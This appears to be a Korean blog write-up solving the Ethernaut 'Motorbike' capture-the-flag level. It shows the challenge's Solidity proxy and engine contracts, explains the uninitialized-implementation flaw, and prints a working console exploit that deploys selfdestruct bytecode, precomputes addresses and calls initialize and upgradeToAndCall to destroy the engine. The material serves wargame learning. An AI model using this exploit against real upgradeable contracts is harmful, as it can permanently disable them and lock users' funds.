---
{"title":"25. Motorbike","date":"2026-12-11","category":"ctf","section":["ethernaut 문제 올클리어"],"tags":["Ethernaut","Web3","Solidity"],"summary":"Ethernaut Motorbike 풀이."}
---

# 25. Motorbike

다음 문제는 `Motorbike`이다.

````challenge
Ethernaut의 오토바이에는 최신 업그레이드 가능한 엔진 설계가 있습니다.

당신은 이 엔진을 `selfdestruct` 시켜서 오토바이를 더 이상 사용할 수 없게 만들 수 있을까요?
````

````solidity
/ SPDX-License-Identifier: MIT
pragma solidity <0.7.0;

import "openzeppelin-contracts-06/utils/Address.sol";
import "openzeppelin-contracts-06/proxy/Initializable.sol";

contract Motorbike {
    // keccak-256 hash of "eip1967.proxy.implementation" subtracted by 1
    bytes32 internal constant _IMPLEMENTATION_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    struct AddressSlot {
        address value;
    }

    // Initializes the upgradeable proxy with an initial implementation specified by `_logic`.
    constructor(address _logic) public {
        require(Address.isContract(_logic), "ERC1967: new implementation is not a contract");
        _getAddressSlot(_IMPLEMENTATION_SLOT).value = _logic;
        (bool success,) = _logic.delegatecall(abi.encodeWithSignature("initialize()"));
        require(success, "Call failed");
    }

    // Delegates the current call to `implementation`.
    function _delegate(address implementation) internal virtual {
        // solhint-disable-next-line no-inline-assembly
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), implementation, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }

    // Fallback function that delegates calls to the address returned by `_implementation()`.
    // Will run if no other function in the contract matches the call data
    fallback() external payable virtual {
        _delegate(_getAddressSlot(_IMPLEMENTATION_SLOT).value);
    }

    // Returns an `AddressSlot` with member `value` located at `slot`.
    function _getAddressSlot(bytes32 slot) internal pure returns (AddressSlot storage r) {
        assembly {
            r_slot := slot
        }
    }
}

contract Engine is Initializable {
    // keccak-256 hash of "eip1967.proxy.implementation" subtracted by 1
    bytes32 internal constant _IMPLEMENTATION_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    address public upgrader;
    uint256 public horsePower;

    struct AddressSlot {
        address value;
    }

    function initialize() external initializer {
        horsePower = 1000;
        upgrader = msg.sender;
    }

    // Upgrade the implementation of the proxy to `newImplementation`
    // subsequently execute the function call
    function upgradeToAndCall(address newImplementation, bytes memory data) external payable {
        _authorizeUpgrade();
        _upgradeToAndCall(newImplementation, data);
    }

    // Restrict to upgrader role
    function _authorizeUpgrade() internal view {
        require(msg.sender == upgrader, "Can't upgrade");
    }

    // Perform implementation upgrade with security checks for UUPS proxies, and additional setup call.
    function _upgradeToAndCall(address newImplementation, bytes memory data) internal {
        // Initial upgrade and setup call
        _setImplementation(newImplementation);
        if (data.length > 0) {
            (bool success,) = newImplementation.delegatecall(data);
            require(success, "Call failed");
        }
    }

    // Stores a new address in the EIP1967 implementation slot.
    function _setImplementation(address newImplementation) private {
        require(Address.isContract(newImplementation), "ERC1967: new implementation is not a contract");
        AddressSlot storage r;
        assembly {
            r_slot := _IMPLEMENTATION_SLOT
        }
        r.value = newImplementation;
    }
}
````

원리 자체는 간단한데, 함정이 하나 있다.

취약점은
- `Motorbike(프록시)`가 생성될 때 `initialize()`를 `delegatecall`로 호출한다. 그래서 초기화 기록은 프록시의 저장공간에만 남는다.
- `Engine(로직 컨트랙트)` 자체는 초기화가 안 된 상태이다. 그래서 아무나 Engine 주소로 `initialize()`를 직접 호출해서 `upgrade`가 될 수 있다.
- `upgrader`가 되면 `upgradeToAndCall(폭탄 컨트랙트, data)`를 호출할 수 있다. 이 함수는 폭탄을 Engine의 문맥으로 `delegatecall`하고, 폭탄 안의 `selfdestruct`가 실행되면서 `Engine`이 삭제된다.

````console
const bombTx = await web3.eth.sendTransaction({ from: player, data: "0x6133ff6000526002601ef3" })
const bomb = bombTx.contractAddress
bomb

function createAddr(sender, nonce) {
  let n = nonce.toString(16); if (n.length % 2) n = "0" + n;
  const nr = nonce === 0 ? "80" : nonce < 0x80 ? n : (0x80 + n.length / 2).toString(16) + n;
  const payload = "94" + sender.toLowerCase().slice(2) + nr;
  return web3.utils.toChecksumAddress("0x" + web3.utils.sha3("0x" + (0xc0 + payload.length / 2).toString(16) + payload).slice(-40));
}
const nonce = await web3.eth.getTransactionCount(level)
const engine = createAddr(level, nonce)
const bike = createAddr(level, nonce + 1)
engine; bike

const enc = (sig, types, vals) => web3.eth.abi.encodeFunctionSignature(sig) + web3.eth.abi.encodeParameters(types, vals).slice(2)
await ethereum.request({ method: "wallet_sendCalls", params: [{
  version: "2.0.0", from: player, chainId: "0xaa36a7", atomicRequired: true,
  calls: [
    { to: ethernaut.address, data: ethernaut.contract.methods.createLevelInstance(level).encodeABI() },
    { to: engine, data: enc("initialize()", [], []) },
    { to: engine, data: enc("upgradeToAndCall(address,bytes)", ["address","bytes"], [bomb, "0x00"]) }
  ]
}]})

await web3.eth.getCode(engine)   
await web3.eth.getCode(bike)     
await ethernaut.submitLevelInstance(bike)
````

이번 라운드는 인스턴스를 만들지도 않고 내가 직접 두 바이트짜리 컨트랙트를 만들고 주소를 미리 계산해서 콘솔에서 레벨인스턴스를 제출하는 과정으로 클리어했다. 따라서 성공 콘솔 스크린샷은 없지만 새로고침하니 클리어 판정으로 되어있었다.
